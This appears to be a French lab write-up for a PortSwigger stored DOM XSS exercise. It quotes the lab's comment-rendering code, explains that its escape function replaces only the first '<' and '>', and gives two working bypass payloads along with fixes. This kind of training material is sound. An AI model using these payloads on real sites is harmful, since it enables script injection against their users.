---
icon: code
---

# XSS DOM stocké

### Stored DOM XSS

{% embed url="https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-stored" %}

Ce laboratoire démontre une vulnérabilité DOM stockée dans la fonctionnalité de commentaires du blog. Pour résoudre le lab, exploiter cette vulnérabilité afin d’exécuter la fonction `alert()`.

si on insère dans la zone de commentaires le classique `script` :

```javascript
<script>alert(0)</script>
```

on remarque que le site supprime une partie du commentaire.

<figure><img src="../../.gitbook/assets/{4BB37EC5-B761-46BD-9EC4-FD5CF0A0CB2D}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{51EBE8E6-EF84-4721-9597-2CA33135B2FD}.png" alt=""><figcaption></figcaption></figure>

Voici la fonction en question :

```javascript
function loadComments(postCommentPath) {
    let xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            let comments = JSON.parse(this.responseText);
            displayComments(comments);
        }
    };
    xhr.open("GET", postCommentPath + window.location.search);
    xhr.send();

    function escapeHTML(html) {
        return html.replace('<', '&lt;').replace('>', '&gt;');
    }

    function displayComments(comments) {
        let userComments = document.getElementById("user-comments");

        for (let i = 0; i < comments.length; ++i)
        {
            comment = comments[i];
            let commentSection = document.createElement("section");
            commentSection.setAttribute("class", "comment");

            let firstPElement = document.createElement("p");

            let avatarImgElement = document.createElement("img");
            avatarImgElement.setAttribute("class", "avatar");
            avatarImgElement.setAttribute("src", comment.avatar ? escapeHTML(comment.avatar) : "/resources/images/avatarDefault.svg");

            if (comment.author) {
                if (comment.website) {
                    let websiteElement = document.createElement("a");
                    websiteElement.setAttribute("id", "author");
                    websiteElement.setAttribute("href", comment.website);
                    firstPElement.appendChild(websiteElement)
                }

                let newInnerHtml = firstPElement.innerHTML + escapeHTML(comment.author)
                firstPElement.innerHTML = newInnerHtml
            }

            if (comment.date) {
                let dateObj = new Date(comment.date)
                let month = '' + (dateObj.getMonth() + 1);
                let day = '' + dateObj.getDate();
                let year = dateObj.getFullYear();

                if (month.length < 2)
                    month = '0' + month;
                if (day.length < 2)
                    day = '0' + day;

                dateStr = [day, month, year].join('-');

                let newInnerHtml = firstPElement.innerHTML + " | " + dateStr
                firstPElement.innerHTML = newInnerHtml
            }

            firstPElement.appendChild(avatarImgElement);

            commentSection.appendChild(firstPElement);

            if (comment.body) {
                let commentBodyPElement = document.createElement("p");
                commentBodyPElement.innerHTML = escapeHTML(comment.body);

                commentSection.appendChild(commentBodyPElement);
            }
            commentSection.appendChild(document.createElement("p"));

            userComments.appendChild(commentSection);
        }
    }
};
```

* La fonction `escapeHTML(html)` n’échappe **que la première** occurrence de `<` et `>` (utilisation de `replace` simple).
* Comme le code utilise ensuite `innerHTML` pour insérer les valeurs, des balises malveillantes peuvent subsister et être interprétées par le navigateur.
* Le filtrage n’est donc effectif que pour le premier match ; les occurrences suivantes restent vulnérables.

<figure><img src="../../.gitbook/assets/{EB54F97A-8555-4C2D-AF79-A18288E9D71B}.png" alt=""><figcaption></figcaption></figure>

* Utiliser un remplacement global (`replaceAll` ou une expression régulière globale) pour échapper **toutes** les occurrences de `<` et `>`.
* Éviter d’utiliser `innerHTML` pour des données non fiables ; préférer `textContent` ou `createTextNode`

<figure><img src="../../.gitbook/assets/{10F31C2E-40F6-4FF7-92C3-03DC5B7275D3}.png" alt=""><figcaption></figcaption></figure>

Payloads exploitables

* Fermer puis injecter un script :

```javascript
<><script>alert(0)</script>
```

* Forcer une erreur d’image pour déclencher `onerror:`

```javascript
<><img src=0 onerror=alert(0)>
```

Ces payloads fonctionnent parce que seuls quelques caractères sont transformés et que des occurrences supplémentaires de `<`/`>` restent interprétables.

<figure><img src="../../.gitbook/assets/{E753AEC8-197D-4ABB-8F7E-CAAA0C60147E}.png" alt=""><figcaption></figcaption></figure>
